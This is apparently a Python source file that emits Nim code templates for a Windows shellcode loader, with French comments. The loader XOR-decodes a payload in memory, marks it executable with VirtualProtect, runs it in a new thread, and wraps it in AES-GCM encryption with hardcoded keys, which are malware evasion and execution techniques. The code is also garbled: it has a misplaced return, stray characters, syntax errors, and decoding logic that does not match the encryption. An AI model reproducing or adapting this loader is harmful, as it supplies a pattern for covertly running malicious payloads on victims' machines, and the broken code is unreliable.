def xor_cypher():
    return"""
proc xor_tab(tab: array[322,byte]): array[322,byte] =
    var copy: array[322,byte] = tab
    for i in 0 ..< tab.len:
        copy[i] = tab[i] xor 0x41
    return copy

    """



def aes_cypher():
    return
"""
proc initial_vector():array[12, byte] =
  var iv: array[12, byte]
  for i in 0..<12:
    iv[i] = byte(i * 3)

  return iv

proc generate_key():array[32, byte]=
  var key: array[32, byte]
  for i in 0..<32:
    key[i] = byte(i + 10)

  return key
  

proc exec_just_in_time(param: LPVOID): DWORD {.stdcall.} =
  # Récupérer les paramètres
  let params = cast[ptr ThreadParams](param)
  let shellcodeAddr = cast[ptr UncheckedArray[byte]](params.memAddr)
  
  # Déchiffrer directement en mémoire
  for i in 0 ..< params.shellcodeLen:
    shellcodeAddr[i] = shellcodeAddr[i] xor 0x41
  


  # Changer permissions pour exécution
  var oldProtect: DWORD
  discard VirtualProtect(params.memAddr, cast[SIZE_T](params.shellcodeLen), 
                         PAGE_EXECUTE_READ, addr oldProtect)
  
  # Exécuter le shellcode déchiffré
  let shellcodeFunc = cast[proc() {.stdcall.}](params.memAddr)
  shellcodeFunc()
  
  return 0

proc exec_thread_with_aes(shellcode_obf: array[322, byte],tag: array[16, byte],ctx: GCM[aes256]):
  let processId = GetCurrentProcessId()
  echo "Current process ID: ", processId
  
  # Allouer mémoire
  var allocated: LPVOID = VirtualAlloc(nil, shellcode_obf.len, MEM_COMMIT, PAGE_READWRITE)

  
  # Copier le shellcode obfusqué
  copyMem(allocated, unsafeAddr shellcode_obf[0], shellcode_obf.len)
  
  # Préparer les paramètres
  var thread_param = cast[ptr ThreadParams](alloc(sizeof(ThreadParams)))
  thread_param.memAddr = allocated
  thread_param.shellcodeLen = shellcode_obf.len
  
  # Créer le thread
  var threadId: DWORD
  let thread = CreateThread(
    nil,
    0,
    cast[LPTHREAD_START_ROUTINE](exec_just_in_time),
    cast[LPVOID](thread_param),  # Passer le pointeur
    0,
    addr threadId
  )sd

  if thread == 0:
    echo "Thread creation failed"
    dealloc(thread_param)
    discard VirtualFree(allocated, 0, MEM_RELEASE)
    return
  
  echo "Thread created with ID: ", threadId
  discard WaitForSingleObject(thread, INFINITE)
  discard CloseHandle(thread)
  
  # Nettoyer
  dealloc(thread_param)
  discard VirtualFree(allocated, 0, MEM_RELEASE)



var iv: array[12, byte]
iv = initial_vector():


var key: array[32, byte]
key = generate_key()



# Tag d'authentification (128 bits)
var tag: array[16, byte]
var shellcode_enc: array[shellcode.len, byte]
# Chiffrement avec GCM
var ctx: GCM[aes256]
ctx.init(key, iv, @[])  # @[] = pas de données additionnelles authentifiées
ctx.encrypt(shellcode, shellcode_enc)
ctx.getTag(tag)
ctx.clear()
# Obfusquer et exécuter
exec_thread_with_aes(shellcode_enc,tag,ctx)


echo "Chiffré (hex): ", shellcode_enc.toHex()
echo "Tag d'authentification: ", tag.toHex()

# Déchiffrement et vérification
var decrypted = newSeq[byte](shellcode_enc.len)
ctx.init(key, iv, @[])
ctx.decrypt(shellcode_enc, decrypted)



# Vérification du tag
var verifyTag: array[16, byte]
ctx.getTag(verifyTag)

if tag == verifyTag:
  echo "✓ Tag vérifié : message authentique"
  var messageDecrypte = newString(decrypted.len)
  for i in 0..<decrypted.len:
    messageDecrypte[i] = char(decrypted[i])
  echo "Déchiffré: ", messageDecrypte
else:
  echo "✗ Erreur : message modifié ou corrompu"

ctx.clear()
echo ""


"""
    